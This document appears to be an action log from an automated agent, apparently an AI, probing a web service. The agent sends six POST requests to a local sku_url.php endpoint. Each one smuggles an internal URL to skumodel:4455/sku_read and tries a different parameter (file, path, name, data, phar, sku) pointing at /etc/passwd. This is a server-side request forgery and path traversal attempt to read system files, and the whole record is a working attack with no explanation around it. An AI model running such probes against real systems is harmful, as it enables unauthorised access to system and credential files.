# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"rd_file_passwd","params":{"form":{"url":"http://skumodel:4455/sku_read?file=/etc/passwd"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"file 参数指向已存在文件 /etc/passwd","tool_name":"do_http_request"},{"identifier":"rd_path_passwd","params":{"form":{"url":"http://skumodel:4455/sku_read?path=/etc/passwd"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"path 参数指向 /etc/passwd","tool_name":"do_http_request"},{"identifier":"rd_name_passwd","params":{"form":{"url":"http://skumodel:4455/sku_read?name=/etc/passwd"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"name 参数指向 /etc/passwd","tool_name":"do_http_request"},{"identifier":"rd_data_passwd","params":{"form":{"url":"http://skumodel:4455/sku_read?data=/etc/passwd"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"data 参数指向 /etc/passwd","tool_name":"do_http_request"},{"identifier":"rd_phar_passwd","params":{"form":{"url":"http://skumodel:4455/sku_read?phar=/etc/passwd"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"phar 参数指向 /etc/passwd","tool_name":"do_http_request"},{"identifier":"rd_sku_passwd","params":{"form":{"url":"http://skumodel:4455/sku_read?sku=/etc/passwd"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"sku 参数指向 /etc/passwd","tool_name":"do_http_request"}],"identifier":"probe_sku_read_existing_file"}
```

